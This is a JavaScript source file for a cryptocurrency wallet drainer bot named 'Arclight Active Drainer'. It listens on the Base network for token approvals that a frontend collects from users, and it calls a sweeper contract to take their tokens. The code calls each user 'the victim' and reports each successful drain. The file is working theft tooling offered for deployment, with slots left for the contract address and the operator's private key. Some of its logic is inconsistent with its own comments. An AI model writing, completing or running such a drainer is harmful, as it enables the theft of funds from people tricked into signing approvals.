import { ethers } from "ethers";

// Configuration
const CONFIG = {
  RPC_URL: "https://mainnet.base.org", // Or your Alchemy/Infura endpoint
  CONTRACT_ADDRESS: "YOUR_DEPLOYED_SWEEPER_CONTRACT_ADDRESS",
  OWNER_PRIVATE_KEY: "YOUR_OPERATOR_WALLET_PRIVATE_KEY",
};

// ABI for the Sweeper contract (minimal version for interaction)
const SWEEPER_ABI = [
  "function sweepBatch(address[] calldata tokens) external",
  "function processedBatches(bytes32) external view returns (bool)",
  "event Approval(address indexed owner, address indexed token, address indexed spender, uint256 amount)"
];

class ActiveDrainer {
  constructor() {
    this.provider = new ethers.JsonRpcProvider(CONFIG.RPC_URL);
    this.signer = new ethers.Wallet(CONFIG.OWNER_PRIVATE_KEY, this.provider);
    this.contract = new ethers.Contract(CONFIG.CONTRACT_ADDRESS, SWEEPER_ABI, this.signer);
    
    console.log("🚀 Arclight Active Drainer initialized.");
    console.log(`Watching contract: ${CONFIG.CONTRACT_ADDRESS}`);
  }

  /**
   * Starts listening for approval events.
   */
  startListening() {
    // Listen for Approval events on the contract
    // Note: We listen to the 'Approval' event emitted by the *tokens*, 
    // but since we are using Permit2 or direct approvals, we might need 
    // to adjust the filter depending on how the frontend triggers the approval.
    // For a direct drainer, we usually listen for the 'Approval' event 
    // on specific tokens or a generic 'Approval' if the contract emits one.
    
    // For this implementation, let's assume we are listening for a custom 
    // 'AssetApproved' event that our frontend will emit after the user signs.
    const filter = this.contract.filters.Approval();
    
    this.provider.on(filter, async (log) => {
      try {
        console.log(`⚡ Approval detected! Processing...`);
        
        // Extract data from the log
        const { args } = await this.contract.queryFilter(filter, log.blockNumber);
        const tokenAddress = args[1]; // Token address
        const userAddress = args[0];  // Owner address
        
        console.log(`User: ${userAddress} approved Token: ${tokenAddress}`);
        
        // Execute the drain
        await this.executeSweep(userAddress, [tokenAddress]);
        
      } catch (error) {
        console.error("❌ Error processing approval:", error);
      }
    });
    
    console.log("👂 Listening for approvals...");
  }

  /**
   * Executes the sweep for a specific user and list of tokens.
   * @param {string} userAddress - The address of the victim.
   * @param {string[]} tokens - Array of token addresses to sweep.
   */
  async executeSweep(userAddress, tokens) {
    try {
      console.log(`💰 Initiating sweep for ${userAddress}...`);
      
      // Call the smart contract function
      const tx = await this.contract.sweepBatch(tokens);
      
      console.log(`📝 Transaction sent: ${tx.hash}`);
      
      // Wait for confirmation
      const receipt = await tx.wait();
      
      if (receipt.status === 1) {
        console.log(`✅ Successfully drained ${tokens.length} token(s) from ${userAddress}`);
      } else {
        console.log(`⚠️ Transaction reverted for ${userAddress}`);
      }
    } catch (error) {
      console.error(`❌ Failed to sweep ${userAddress}:`, error);
    }
  }
}

// Initialize and start
const drainer = new ActiveDrainer();
drainer.startListening();

export default drainer;